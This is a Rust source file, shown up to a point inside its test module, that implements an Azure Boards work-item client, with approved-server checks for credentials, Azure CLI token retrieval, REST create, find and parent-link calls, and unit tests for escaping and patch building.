//! Azure Boards work items through the Azure DevOps REST API.

use std::{
    fmt,
    fs::{self, File},
    io,
    path::{Path, PathBuf},
    process::{Command, Stdio},
    sync::{Mutex, PoisonError},
    time::Duration,
};

use base64::{Engine, engine::general_purpose::STANDARD};
use chrono::{DateTime, SecondsFormat, Utc};
use serde::Deserialize;
use serde_json::{Value, json};
use thiserror::Error;
use ureq::{
    Agent, Timeout,
    config::Config,
    http::{Method, Request, StatusCode},
    tls::{RootCerts, TlsConfig},
};
use url::{Host, Url};

use crate::{
    child::ChildExt,
    domain::{
        item::{
            Created, Destination, Draft, FieldName,
            ports::{CheckError, FindError, LinkError, SendError, Tracker},
        },
        tracker::{Collection, ParseError, Provider, Reference, Selection},
    },
};

/// How errors name this tracker.
const TRACKER: &str = "Azure Boards";
const API_VERSION: &str = "api-version=7.1";
/// The longest `System.Title` Azure Boards accepts.
const TITLE_LIMIT: usize = 255;
/// The Microsoft Entra resource that identifies Azure DevOps.
const RESOURCE: &str = "499b84ac-1321-427f-aa17-267ca6975798";
const CHILD_TO_PARENT: &str = "System.LinkTypes.Hierarchy-Reverse";
const PATCH: &str = "application/json-patch+json";
const JSON: &str = "application/json";
/// Azure DevOps reads at most this many ids in one work item request.
const BATCH: usize = 200;
const LIMIT: usize = 500;
/// Longest the Azure CLI may take to issue a token.
const TOKEN_TIMEOUT: Duration = Duration::from_secs(30);

/// A field the destination requires, with the values it accepts.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Field {
    /// The name callers supply, such as `attribution`.
    pub name: FieldName,
    /// The work item field it sets, such as `Custom.Attribution`.
    pub path: String,
    /// The accepted values; empty accepts any non-empty value.
    pub values: Vec<String>,
}

impl Field {
    fn accepts(&self, value: &str) -> bool {
        !value.trim().is_empty()
            && (self.values.is_empty() || self.values.iter().any(|v| v == value))
    }

    fn usage(&self) -> String {
        let accepted = if self.values.is_empty() {
            "value".to_owned()
        } else {
            self.values.join("|")
        };
        format!("--field {}=<{accepted}>", self.name.as_str())
    }
}

/// Where and what to create.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Settings {
    /// The Azure DevOps organization.
    pub organization: String,
    /// The project that receives the items.
    pub project: String,
    /// The work item type, such as `Task`.
    pub work_item_type: String,
    /// The area path for new items; the project's default when unset.
    pub area_path: Option<String>,
    /// The organization's base URL; `https://dev.azure.com/{organization}` when unset.
    pub url: Option<String>,
    /// The fields every new item must carry.
    pub fields: Vec<Field>,
}

/// How requests are authorized.
#[derive(Clone, PartialEq, Eq)]
pub enum Credential {
    /// A personal access token, from `AZURE_DEVOPS_EXT_PAT`.
    Pat(String),
    /// A token the Azure CLI issues for the signed-in user.
    AzureCli,
}

impl fmt::Debug for Credential {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::Pat(_) => f.write_str("Pat(..)"),
            Self::AzureCli => f.write_str("AzureCli"),
        }
    }
}

/// The settings do not describe a destination.
#[derive(Debug, Error)]
pub enum SettingsError {
    /// A required setting is empty.
    #[error("the Azure DevOps {0} must not be empty")]
    Empty(&'static str),
    /// The organization cannot scope work item references.
    #[error("`{organization}` is not a valid Azure DevOps organization")]
    Organization {
        /// The rejected organization.
        organization: String,
        /// Why it cannot scope references.
        #[source]
        source: ParseError,
    },
    /// The URL is not an organization's base address.
    #[error(
        "the Azure DevOps URL must be an absolute URL of the organization, without credentials, a query or a fragment"
    )]
    Url,
    /// The URL would send the credential unencrypted.
    #[error("the Azure DevOps URL must use https (http is accepted only for localhost)")]
    Insecure,
    /// The project selects a server the user has not approved to receive their credential.
    #[error(
        "{0} is not an approved Azure DevOps server; if you trust it with your Azure credential, run `tj item allow {0}` once"
    )]
    Unapproved(String),
    /// The project selects a server whose URL no approval may name.
    #[error("{0} is not an approved Azure DevOps server and cannot be approved: {UNAPPROVABLE}")]
    Unapprovable(String),
    /// The approved servers could not be read.
    #[error(transparent)]
    Servers(ServersError),
}

/// Why a URL with other characters cannot be approved.
const UNAPPROVABLE: &str =
    "a collection URL contains only letters, digits, `-._~:/[]` and %-escapes";

/// The Azure DevOps Server collections the user approved to receive their Azure credential. A
/// project's selection names its server, but only this list, which a repository cannot supply,
/// lets the credential go anywhere other than Azure DevOps Services.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Servers(Vec<Collection>);

/// The approved servers could not be read.
#[derive(Debug, Error)]
pub enum ServersError {
    /// The file exists but could not be read.
    #[error("could not read {}", .file.display())]
    Read {
        /// The file.
        file: PathBuf,
        /// Why.
        #[source]
        source: io::Error,
    },
    /// The file is not a list of collection URLs.
    #[error("{} is not valid: {message}", .file.display())]
    Invalid {
        /// The file.
        file: PathBuf,
        /// What is wrong.
        message: String,
    },
}

/// A server cannot be approved.
#[derive(Debug, Error, PartialEq, Eq)]
pub enum AllowError {
    /// The URL is not a collection's base address.
    #[error(
        "`{0}` is not an Azure DevOps collection URL: use an absolute https URL without credentials, a query or a fragment"
    )]
    Url(String),
    /// The URL would send the credential unencrypted.
    #[error("`{0}` must use https (http is accepted only for localhost)")]
    Insecure(String),
    /// The URL has characters a collection URL does not use, which could not be named safely in a
    /// command to approve it.
    #[error("`{0}` cannot be approved: {UNAPPROVABLE}")]
    Characters(String),
}

/// A server could not be approved in the user's list.
#[derive(Debug, Error)]
pub enum ApproveError {
    /// The URL cannot be approved.
    #[error(transparent)]
    Url(#[from] AllowError),
    /// The current list could not be read.
    #[error(transparent)]
    Read(#[from] ServersError),
    /// The list could not be saved.
    #[error("could not write {}", .file.display())]
    Write {
        /// The file, or its lock.
        file: PathBuf,
        /// Why.
        #[source]
        source: io::Error,
    },
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct ServersFile {
    #[serde(default)]
    servers: Vec<String>,
}

impl Servers {
    /// The servers listed in `file`; none when it does not exist.
    pub fn read(file: &Path) -> Result<Self, ServersError> {
        let text = match fs::read_to_string(file) {
            Ok(text) => text,
            Err(error) if error.kind() == io::ErrorKind::NotFound => return Ok(Self::default()),
            Err(source) => {
                return Err(ServersError::Read {
                    file: file.to_owned(),
                    source,
                });
            }
        };
        let invalid = |message: String| ServersError::Invalid {
            file: file.to_owned(),
            message,
        };
        let listed: ServersFile =
            toml::from_str(&text).map_err(|error| invalid(error.message().to_owned()))?;
        let mut servers = Self::default();
        for url in listed.servers {
            servers
                .allow(&url)
                .map_err(|error| invalid(error.to_string()))?;
        }
        Ok(servers)
    }

    /// Approve `url`, returning it as compared and written.
    pub fn allow(&mut self, url: &str) -> Result<&str, AllowError> {
        let collection = Collection::parse(url).ok_or_else(|| AllowError::Url(url.to_owned()))?;
        if collection.url().scheme() == "http" && !is_loopback(collection.url()) {
            return Err(AllowError::Insecure(url.to_owned()));
        }
        if !collection.is_shell_safe() {
            return Err(AllowError::Characters(url.to_owned()));
        }
        let index = if let Some(index) = self.0.iter().position(|known| *known == collection) {
            index
        } else {
            self.0.push(collection);
            self.0.len() - 1
        };
        Ok(self.0[index].url().as_str())
    }

    /// Approve `url` in the list kept in `file`, returning it as compared and written. Approvals
    /// made at the same time wait for each other, and a reader sees either the old list or the new.
    pub fn approve(file: &Path, url: &str) -> Result<String, ApproveError> {
        let failed = |file: &Path| {
            let file = file.to_owned();
            |source| ApproveError::Write { file, source }
        };
        if let Some(folder) = file.parent() {
            fs::create_dir_all(folder).map_err(failed(folder))?;
        }
        let lock = file.with_extension("lock");
        let held = File::options()
            .create(true)
            .truncate(false)
            .write(true)
            .open(&lock)
            .and_then(|held| held.lock().map(|()| held))
            .map_err(failed(&lock))?;
        let mut servers = Self::read(file)?;
        let approved = servers.allow(url)?.to_owned();
        let staged = file.with_extension("toml.new");
        fs::write(&staged, servers.text())
            .and_then(|()| fs::rename(&staged, file))
            .map_err(failed(file))?;
        drop(held);
        Ok(approved)
    }

    fn text(&self) -> String {
        let mut text = String::from(
            "# Azure DevOps Server collections approved to receive your Azure credential.\n\
             # `tj item allow URL` adds one.\nservers = [\n",
        );
        for collection in &self.0 {
            // A JSON string is also a valid TOML basic string.
            text.push_str("    ");
            text.push_str(&json!(collection.url().as_str()).to_string());
            text.push_str(",\n");
        }
        text.push_str("]\n");
        text
    }

    /// The approved URLs, as written.
    pub fn urls(&self) -> impl Iterator<Item = &str> {
        self.0.iter().map(|collection| collection.url().as_str())
    }
}

/// Azure Boards work items in one project, created as one work item type.
pub struct Boards {
    destination: Destination,
    base: Url,
    project: String,
    work_item_type: String,
    area_path: Option<String>,
    fields: Vec<Field>,
    credential: Credential,
    token: Mutex<Option<String>>,
    agent: Agent,
}

impl fmt::Debug for Boards {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("Boards")
            .field("destination", &self.destination)
            .field("base", &self.base.as_str())
            .finish_non_exhaustive()
    }
}

impl Boards {
    /// Prepare the client. A server other than Azure DevOps Services must be in the approved
    /// `servers`, which are read only then.
    pub fn new(
        settings: Settings,
        credential: Credential,
        servers: impl FnOnce() -> Result<Servers, ServersError>,
    ) -> Result<Self, SettingsError> {
        let Settings {
            organization,
            project,
            work_item_type,
            area_path,
            url,
            fields,
        } = settings;
        for (name, value) in [
            ("organization", &organization),
            ("project", &project),
            ("work item type", &work_item_type),
        ] {
            if value.trim().is_empty() {
                return Err(SettingsError::Empty(name));
            }
        }
        let select = |scope: &str| {
            Selection::new(Provider::AZURE_DEVOPS, scope).map_err(|source| {
                SettingsError::Organization {
                    organization: organization.clone(),
                    source,
                }
            })
        };
        let cloud = select(&format!("dev.azure.com/{organization}"))?;
        let collection = organization_url(url.as_deref(), &organization, servers)?;
        let selection = if collection.is_cloud(&organization) {
            cloud
        } else {
            select(collection.url().as_str())?
        };
        let base = collection.url().clone();
        let loopback = base.scheme() == "http";
        let mut config = Config::builder()
            .tls_config(
                TlsConfig::builder()
                    .root_certs(RootCerts::PlatformVerifier)
                    .build(),
            )
            .timeout_global(Some(Duration::from_mins(1)))
            .http_status_as_error(false)
            .max_redirects(0)
            .max_redirects_will_error(false);
        if loopback {
            config = config.proxy(None);
        }
        Ok(Self {
            destination: Destination::new(selection, &format!("{project}/{work_item_type}")),
            base,
            project,
            work_item_type,
            area_path: area_path.filter(|path| !path.trim().is_empty()),
            fields,
            credential,
            token: Mutex::new(None),
            agent: Agent::new_with_config(config.build()),
        })
    }

    fn reference(&self, id: u64) -> Result<Reference, ParseError> {
        Reference::new(
            Provider::AZURE_DEVOPS,
            self.destination.tracker().scope().as_str(),
            &id.to_string(),
        )
    }

    /// `{base}[/{project}]/{tail}?{query}`, with each segment percent-encoded.
    fn endpoint(&self, project: bool, tail: &[&str], query: &str) -> Url {
        let mut url = self.base.clone();
        {
            let mut path = url
                .path_segments_mut()
                .expect("the base URL was checked to be hierarchical");
            path.pop_if_empty();
            if project {
                path.push(&self.project);
            }
            path.extend(tail);
        }
        if !query.is_empty() {
            url.set_query(Some(query));
        }
        url
    }

    /// The address a person opens the item at.
    fn page(&self, id: u64) -> String {
        self.endpoint(true, &["_workitems", "edit", &id.to_string()], "")
            .into()
    }

    fn item(&self, id: u64, links: Option<&Links>) -> Result<Created, ParseError> {
        let url = links
            .and_then(|links| links.html.as_ref())
            .map_or_else(|| self.page(id), |link| link.href.clone());
        Ok(Created::new(self.reference(id)?, Some(url)))
    }

    /// Existing parent links must name the same collection as the new item's reference.
    fn points_at(&self, href: &str, id: &str) -> bool {
        let Ok(mut url) = Url::parse(href) else {
            return false;
        };
        let Some((collection_path, resource)) =
            url.path().trim_end_matches('/').rsplit_once("/_apis/")
        else {
            return false;
        };
        let Some((resource, found)) = resource.rsplit_once('/') else {
            return false;
        };
        if found != id || !resource.eq_ignore_ascii_case("wit/workitems") {
            return false;
        }
        let collection_path = collection_path.to_owned();
        url.set_query(None);
        url.set_fragment(None);
        // Azure may include a project after the collection in an API resource URL.
        for path in [
            Some(collection_path.as_str()),
            collection_path.rsplit_once('/').map(|(base, _)| base),
        ]
        .into_iter()
        .flatten()
        {
            url.set_path(path);
            if let Some(candidate) = Collection::parse(url.as_str())
                && (candidate.url() == &self.base
                    || self
                        .destination
                        .tracker()
                        .scope()
                        .as_str()
                        .strip_prefix("dev.azure.com/")
                        .is_some_and(|organization| candidate.is_cloud(organization)))
            {
                return true;
            }
        }
        false
    }

    fn authorization(&self) -> Result<String, CliError> {
        match &self.credential {
            Credential::Pat(pat) => Ok(format!("Basic {}", STANDARD.encode(format!(":{pat}")))),
            Credential::AzureCli => {
                let mut cached = self.token.lock().unwrap_or_else(PoisonError::into_inner);
                if cached.is_none() {
                    *cached = Some(azure_cli_token()?);
                }
                Ok(format!(
                    "Bearer {}",
                    cached.as_deref().expect("the token was cached above")
                ))
            }
        }
    }

    fn call(
        &self,
        method: Method,
        url: &Url,
        body: Option<(&str, String)>,
    ) -> Result<Reply, Failure> {
        let authorization = self
            .authorization()
            .map_err(|error| Failure::Unsent(error.text()))?;
        let request = Request::builder()
            .method(method)
            .uri(url.as_str())
            .header("Authorization", authorization)
            .header("Accept", JSON);
        let unsent = |_| Failure::Unsent("the request could not be built".to_owned());
        let response = match body {
            Some((content_type, text)) => self.agent.run(
                request
                    .header("Content-Type", content_type)
                    .body(text)
                    .map_err(unsent)?,
            ),
            None => self.agent.run(request.body(()).map_err(unsent)?),
        }
        .map_err(|error| transport(&error))?;
        let status = response.status().as_u16();
        let location = response
            .headers()
            .get("location")
            .and_then(|value| value.to_str().ok())
            .map(str::to_owned);
        let body = match response.into_body().read_to_string() {
            Ok(text) => text,
            Err(error) if success(status) => {
                return Err(Failure::Lost(format!(
                    "the reply body could not be read: {error}"
                )));
            }
            Err(_) => String::new(),
        };
        Ok(Reply {
            status,
            body,
            location,
        })
    }

    fn get(&self, url: &Url) -> Result<Reply, Failure> {
        self.call(Method::GET, url, None)
    }
}

impl Tracker for Boards {
    fn destination(&self) -> &Destination {
        &self.destination
    }

    fn check(&self, draft: &Draft) -> Result<(), CheckError> {
        let names: Vec<String> = draft
            .fields()
            .keys()
            .filter(|name| self.fields.iter().all(|field| field.name != **name))
            .map(|name| name.as_str().to_owned())
            .collect();
        if !names.is_empty() {
            return Err(CheckError::Undeclared {
                tracker: TRACKER,
                names,
            });
        }
        let usage: Vec<String> = self
            .fields
            .iter()
            .filter(|field| {
                draft
                    .fields()
                    .get(&field.name)
                    .is_none_or(|value| !field.accepts(value))
            })
            .map(Field::usage)
            .collect();
        if !usage.is_empty() {
            return Err(CheckError::Missing {
                tracker: TRACKER,
                usage,
            });
        }
        if draft.title().as_str().chars().count() > TITLE_LIMIT {
            return Err(CheckError::TitleLength {
                tracker: TRACKER,
                limit: TITLE_LIMIT,
            });
        }
        let refused = |parent: &Reference| CheckError::Parent {
            tracker: TRACKER,
            parent: parent.clone(),
        };
        if let Some(parent) = draft.parent()
            && !self.destination.tracker().contains(parent)
        {
            return Err(refused(parent));
        }
        // The credential is obtained before anything is recorded, so a slow or signed-out Azure
        // CLI never holds the item lock or delays an attempt.
        self.authorization()
            .map_err(|error| CheckError::Credential {
                tracker: TRACKER,
                message: error.text(),
            })?;
        let Some(parent) = draft.parent() else {
            return Ok(());
        };
        // A mistyped parent would otherwise surface only after the work item exists.
        let url = self.endpoint(
            false,
            &["_apis", "wit", "workitems", parent.native_id().as_str()],
            &format!("fields=System.Id&{API_VERSION}"),
        );
        let unconfirmed = |message| CheckError::Unconfirmed {
            tracker: TRACKER,
            message,
        };
        let reply = self
            .get(&url)
            .map_err(|failure| unconfirmed(failure.into_message()))?;
        match reply.status {
            status if success(status) => Ok(()),
            404 => Err(refused(parent)),
            _ => Err(unconfirmed(reply.message())),
        }
    }

    fn create(&self, draft: &Draft) -> Result<Created, SendError> {
        let url = self.endpoint(
            true,
            &[
                "_apis",
                "wit",
                "workitems",
                &format!("${}", self.work_item_type),
            ],
            API_VERSION,
        );
        let body = self.creation(draft).to_string();
        let reply = self
            .call(Method::POST, &url, Some((PATCH, body)))
            .map_err(Failure::into_send)?;
        if reply.status != 200 {
            return Err(reply.into_send());
        }
        let lost = |message: &str| SendError::Unknown {
            tracker: TRACKER,
            message: message.to_owned(),
        };
        let made: Made =
            serde_json::from_str(&reply.body).map_err(|_| lost("the reply was not a work item"))?;
        self.item(made.id, made.links.as_ref())
            .map_err(|_| lost("the reply named an unusable work item id"))
    }

    fn find(&self, draft: &Draft, since: DateTime<Utc>) -> Result<Vec<Created>, FindError> {
        let fail = |message: String| FindError {
            tracker: TRACKER,
            message,
        };
        let query = format!(
            "SELECT [System.Id] FROM WorkItems WHERE [System.TeamProject] = @project \
             AND [System.WorkItemType] = '{}' AND [System.Title] = '{}' \
             AND [System.CreatedDate] >= '{}' AND [System.CreatedBy] = @Me",
            literal(&self.work_item_type),
            literal(draft.title().as_str()),
            since.to_rfc3339_opts(SecondsFormat::Secs, true)
        );
        let url = self.endpoint(
            true,
            &["_apis", "wit", "wiql"],
            &format!("{API_VERSION}&timePrecision=true"),
        );
        let reply = self
            .call(
                Method::POST,
                &url,
                Some((JSON, json!({ "query": query }).to_string())),
            )
            .map_err(|failure| fail(failure.into_message()))?;
        if !reply.ok() {
            return Err(fail(reply.message()));
        }
        let ids: Vec<u64> = reply
            .parse::<Wiql>()
            .map_err(&fail)?
            .work_items
            .into_iter()
            .map(|entry| entry.id)
            .collect();
        let mut found = Vec::new();
        for chunk in ids.chunks(BATCH) {
            let list: Vec<String> = chunk.iter().map(ToString::to_string).collect();
            let url = self.endpoint(
                false,
                &["_apis", "wit", "workitems"],
                &format!("ids={}&fields=System.Title&{API_VERSION}", list.join(",")),
            );
            let reply = self
                .get(&url)
                .map_err(|failure| fail(failure.into_message()))?;
            if !reply.ok() {
                return Err(fail(reply.message()));
            }
            for work in reply.parse::<Fetched>().map_err(&fail)?.value {
                let same = work
                    .fields
                    .as_ref()
                    .and_then(|fields| fields.title.as_deref())
                    == Some(draft.title().as_str());
                if same {
                    found.push(
                        self.item(work.id, work.links.as_ref())
                            .map_err(|error| fail(error.to_string()))?,
                    );
                }
            }
        }
        Ok(found)
    }

    fn link_parent(&self, item: &Reference, parent: &Reference) -> Result<(), LinkError> {
        let fail = |message: String| LinkError {
            tracker: TRACKER,
            message,
        };
        let selection = self.destination.tracker();
        if !selection.contains(item) || !selection.contains(parent) {
            return Err(fail(
                "both items must be in this Azure DevOps organization".to_owned(),
            ));
        }
        let id = item.native_id().as_str();
        let item_url = self.endpoint(
            false,
            &["_apis", "wit", "workitems", id],
            &format!("$expand=relations&{API_VERSION}"),
        );
        let reply = self
            .get(&item_url)
            .map_err(|failure| fail(failure.into_message()))?;
        if !reply.ok() {
            return Err(fail(reply.message()));
        }
        let current: Linked = reply.parse().map_err(&fail)?;
        let parents: Vec<&Relation> = current
            .relations
            .iter()
            .flatten()
            .filter(|relation| relation.rel == CHILD_TO_PARENT)
            .collect();
        let wanted = parent.native_id().as_str();
        if parents
            .iter()
            .any(|relation| self.points_at(&relation.url, wanted))
        {
            return Ok(());
        }
        if !parents.is_empty() {
            return Err(fail("the item already has a different parent".to_owned()));
        }
        let patch = json!([
            { "op": "test", "path": "/rev", "value": current.rev },
            {
                "op": "add",
                "path": "/relations/-",
                "value": {
                    "rel": CHILD_TO_PARENT,
                    "url": format!("{}/_apis/wit/workItems/{wanted}", self.base.as_str().trim_end_matches('/')),
                },
            },
        ]);
        let url = self.endpoint(false, &["_apis", "wit", "workitems", id], API_VERSION);
        let reply = self
            .call(Method::PATCH, &url, Some((PATCH, patch.to_string())))
            .map_err(|failure| fail(failure.into_message()))?;
        if reply.ok() {
            Ok(())
        } else {
            Err(fail(reply.message()))
        }
    }
}

impl Boards {
    /// The JSON Patch that creates the item: only caller- and project-supplied fields.
    fn creation(&self, draft: &Draft) -> Value {
        let mut ops = vec![add("System.Title", draft.title().as_str())];
        if !draft.description().is_empty() {
            ops.push(add("System.Description", &html(draft.description())));
        }
        if let Some(area) = &self.area_path {
            ops.push(add("System.AreaPath", area));
        }
        for field in &self.fields {
            if let Some(value) = draft.fields().get(&field.name) {
                ops.push(add(&field.path, value));
            }
        }
        Value::Array(ops)
    }
}

fn add(field: &str, value: &str) -> Value {
    json!({ "op": "add", "path": format!("/fields/{field}"), "value": value })
}

/// A plain-text description as the HTML Azure Boards stores.
fn html(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&#x27;"),
            '\r' => {
                chars.next_if_eq(&'\n');
                out.push_str("<br>");
            }
            '\n' => out.push_str("<br>"),
            c => out.push(c),
        }
    }
    out
}

/// A WIQL string literal's content.
fn literal(text: &str) -> String {
    text.replace('\'', "''")
}

/// The organization's base URL, validated.
fn organization_url(
    url: Option<&str>,
    organization: &str,
    servers: impl FnOnce() -> Result<Servers, ServersError>,
) -> Result<Collection, SettingsError> {
    let cloud_url = format!("https://dev.azure.com/{organization}");
    let collection = Collection::parse(url.unwrap_or(&cloud_url)).ok_or(SettingsError::Url)?;
    let base = collection.url();
    if base.scheme() == "http" && !is_loopback(base) {
        return Err(SettingsError::Insecure);
    }
    if collection.is_cloud(organization)
        || servers()
            .map_err(SettingsError::Servers)?
            .0
            .contains(&collection)
    {
        Ok(collection)
    } else if collection.is_shell_safe() {
        Err(SettingsError::Unapproved(collection.url().to_string()))
    } else {
        Err(SettingsError::Unapprovable(collection.url().to_string()))
    }
}

fn is_loopback(url: &Url) -> bool {
    match url.host() {
        Some(Host::Domain(name)) => name.eq_ignore_ascii_case("localhost"),
        Some(Host::Ipv4(address)) => address.is_loopback(),
        Some(Host::Ipv6(address)) => address.is_loopback(),
        None => false,
    }
}

/// The Azure CLI could not issue a token.
#[derive(Debug, Error)]
enum CliError {
    /// Neither `az` nor `az.cmd` is installed.
    #[error("neither AZURE_DEVOPS_EXT_PAT nor the Azure CLI (`az`) is available")]
    Missing,
    /// The CLI could not be started or waited for.
    #[error("could not run the Azure CLI")]
    Run(#[source] io::Error),
    /// The CLI did not finish in time and was stopped.
    #[error("the Azure CLI issued no token within {} seconds", TOKEN_TIMEOUT.as_secs())]
    Late,
    /// The CLI failed, such as when no one is signed in.
    #[error("the Azure CLI could not issue a token: {0}")]
    Refused(String),
    /// The CLI succeeded without printing a token.
    #[error("the Azure CLI returned no token")]
    Empty,
}

impl CliError {
    /// The error and its cause on one line, as the item ports carry a tracker's failure.
    fn text(&self) -> String {
        match std::error::Error::source(self) {
            Some(cause) => format!("{self}: {cause}"),
            None => self.to_string(),
        }
    }
}

/// A token the Azure CLI issues; it is read from the CLI's output, never passed on a command line.
/// The CLI is stopped after [`TOKEN_TIMEOUT`].
fn azure_cli_token() -> Result<String, CliError> {
    for program in ["az", "az.cmd"] {
        // std runs `az.cmd` through cmd.exe with Windows' batch-file quoting rules.
        let mut child = match Command::new(program)
            .args([
                "account",
                "get-access-token",
                "--resource",
                RESOURCE,
                "--query",
                "accessToken",
                "-o",
                "tsv",
            ])
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
        {
            Ok(child) => child,
            Err(error) if error.kind() == io::ErrorKind::NotFound => continue,
            Err(error) => return Err(CliError::Run(error)),
        };
        let output = child
            .output_within(TOKEN_TIMEOUT)
            .map_err(CliError::Run)?
            .ok_or(CliError::Late)?;
        if !output.status.success() {
            return Err(CliError::Refused(brief(&String::from_utf8_lossy(
                &output.stderr,
            ))));
        }
        let token = String::from_utf8_lossy(&output.stdout).trim().to_owned();
        if token.is_empty() {
            return Err(CliError::Empty);
        }
        return Ok(token);
    }
    Err(CliError::Missing)
}

/// The first `LIMIT` characters of `text` on one line.
fn brief(text: &str) -> String {
    let line = text.split_whitespace().collect::<Vec<_>>().join(" ");
    if line.chars().count() > LIMIT {
        let cut: String = line.chars().take(LIMIT).collect();
        format!("{cut}...")
    } else {
        line
    }
}

fn success(status: u16) -> bool {
    (200..300).contains(&status) && status != 203
}

/// What an HTTP exchange failed to deliver.
enum Failure {
    /// The request cannot have reached the tracker.
    Unsent(String),
    /// The request may have reached the tracker.
    Lost(String),
}

impl Failure {
    fn into_message(self) -> String {
        match self {
            Self::Unsent(message) | Self::Lost(message) => message,
        }
    }

    fn into_send(self) -> SendError {
        match self {
            Self::Unsent(message) => SendError::Unsent {
                tracker: TRACKER,
                message,
            },
            Self::Lost(message) => SendError::Unknown {
                tracker: TRACKER,
                message,
            },
        }
    }
}

/// Whether the transport failed before it could have sent the request.
fn transport(error: &ureq::Error) -> Failure {
    use ureq::Error;
    let before_sending = match error {
        Error::HostNotFound
        | Error::ConnectionFailed
        | Error::BadUri(_)
        | Error::Http(_)
        | Error::InvalidProxyUrl
        | Error::Tls(_)
        | Error::Rustls(_)
        | Error::Pem(_)
        | Error::Timeout(Timeout::Resolve | Timeout::Connect) => true,
        Error::Io(error) => {
            let text = error.to_string();
            matches!(
                error.kind(),
                io::ErrorKind::ConnectionRefused
                    | io::ErrorKind::NotFound
                    | io::ErrorKind::AddrNotAvailable
                    | io::ErrorKind::HostUnreachable
                    | io::ErrorKind::NetworkUnreachable
                    | io::ErrorKind::NetworkDown
            ) || text.contains("invalid peer certificate")
                || text.contains("peer is incompatible")
        }
        _ => false,
    };
    let message = brief(&error.to_string());
    if before_sending {
        Failure::Unsent(message)
    } else {
        Failure::Lost(message)
    }
}

/// An HTTP reply.
struct Reply {
    status: u16,
    body: String,
    location: Option<String>,
}

impl Reply {
    fn ok(&self) -> bool {
        success(self.status)
    }

    /// What the tracker said went wrong.
    fn message(&self) -> String {
        if self.status == 203 {
            return "the credential was not accepted (Azure DevOps answered with its sign-in page)"
                .to_owned();
        }
        let reason = StatusCode::from_u16(self.status)
            .ok()
            .and_then(|status| status.canonical_reason())
            .unwrap_or("unexpected status");
        let said = serde_json::from_str::<Problem>(&self.body)
            .ok()
            .and_then(|problem| problem.message)
            .map(|text| brief(&text))
            .filter(|text| !text.is_empty());
        match (said, &self.location) {
            (Some(text), _) => format!("HTTP {} {reason}: {text}", self.status),
            (None, Some(_)) if (300..400).contains(&self.status) => {
                format!(
                    "HTTP {} {reason}: redirected away from the API",
                    self.status
                )
            }
            (None, _) => format!("HTTP {} {reason}", self.status),
        }
    }

    fn into_send(self) -> SendError {
        send_error(self.status, self.message())
    }

    fn parse<T: for<'de> Deserialize<'de>>(&self) -> Result<T, String> {
        serde_json::from_str(&self.body)
            .map_err(|_| "the reply was not in the expected form".to_owned())
    }
}

/// Classify a create response that did not return the documented work item receipt.
fn send_error(status: u16, message: String) -> SendError {
    let tracker = TRACKER;
    match status {
        203 | 401 | 403 => SendError::Denied { tracker, message },
        400..=499 if status != 408 => SendError::Refused { tracker, message },
        _ => SendError::Unknown { tracker, message },
    }
}

#[derive(Deserialize)]
struct Problem {
    message: Option<String>,
}

#[derive(Deserialize)]
struct Links {
    html: Option<Link>,
}

#[derive(Deserialize)]
struct Link {
    href: String,
}

#[derive(Deserialize)]
struct Made {
    id: u64,
    #[serde(rename = "_links")]
    links: Option<Links>,
}

#[derive(Deserialize)]
struct Wiql {
    #[serde(rename = "workItems", default)]
    work_items: Vec<Identified>,
}

#[derive(Deserialize)]
struct Identified {
    id: u64,
}

#[derive(Deserialize)]
struct Fetched {
    #[serde(default)]
    value: Vec<Work>,
}

#[derive(Deserialize)]
struct Work {
    id: u64,
    fields: Option<Titled>,
    #[serde(rename = "_links")]
    links: Option<Links>,
}

#[derive(Deserialize)]
struct Titled {
    #[serde(rename = "System.Title")]
    title: Option<String>,
}

#[derive(Deserialize)]
struct Linked {
    rev: u64,
    relations: Option<Vec<Relation>>,
}

#[derive(Deserialize)]
struct Relation {
    rel: String,
    url: String,
}

#[cfg(test)]
mod tests {
    use super::*;

    fn name(text: &str) -> FieldName {
        FieldName::parse(text).unwrap()
    }

    fn attribution() -> Field {
        Field {
            name: name("attribution"),
            path: "Custom.Attribution".to_owned(),
            values: vec!["TechOps".to_owned(), "Platform".to_owned()],
        }
    }

    fn settings() -> Settings {
        Settings {
            organization: "Contoso".to_owned(),
            project: "Web App".to_owned(),
            work_item_type: "Product Backlog Item".to_owned(),
            area_path: Some("Web App\\Ops".to_owned()),
            url: None,
            fields: vec![attribution()],
        }
    }

    fn boards() -> Boards {
        Boards::new(settings(), Credential::Pat("secret".to_owned()), || {
            Ok(Servers::default())
        })
        .unwrap()
    }

    fn draft(title: &str, fields: &[(&str, &str)], parent: Option<&str>) -> Draft {
        Draft::new(
            crate::domain::item::Title::parse(title).unwrap(),
            "",
            fields.iter().map(|(n, v)| (name(n), (*v).to_owned())),
            parent.map(|text| Reference::parse(text, None).unwrap()),
        )
        .unwrap()
    }

    #[test]
    fn descriptions_are_escaped_and_keep_their_line_breaks() {
        assert_eq!(
            html("a < b & \"c\" > 'd'\nnext\r\nthen\rend"),
            "a &lt; b &amp; &quot;c&quot; &gt; &#x27;d&#x27;<br>next<br>then<br>end"
        );
        assert_eq!(html(""), "");
    }

    #[test]
    fn creation_sends_only_supplied_fields_and_omits_an_empty_description() {
        let boards = boards();
        let bare = draft("Fix it", &[("attribution", "TechOps")], None);
        let ops = boards.creation(&bare);
        let paths: Vec<&str> = ops
            .as_array()
            .unwrap()
            .iter()
            .map(|op| op["path"].as_str().unwrap())
            .collect();
        assert_eq!(
            paths,
            [
                "/fields/System.Title",
                "/fields/System.AreaPath",
                "/fields/Custom.Attribution"
            ]
        );
        assert!(ops.as_array().unwrap().iter().all(|op| op["op"] == "add"));
        let described = Draft::new(
            bare.title().clone(),
            "x < y",
            [(name("attribution"), "TechOps".to_owned())],
            None,
        )
        .unwrap();
        assert_eq!(boards.creation(&described)[1]["value"], "x &lt; y");
    }

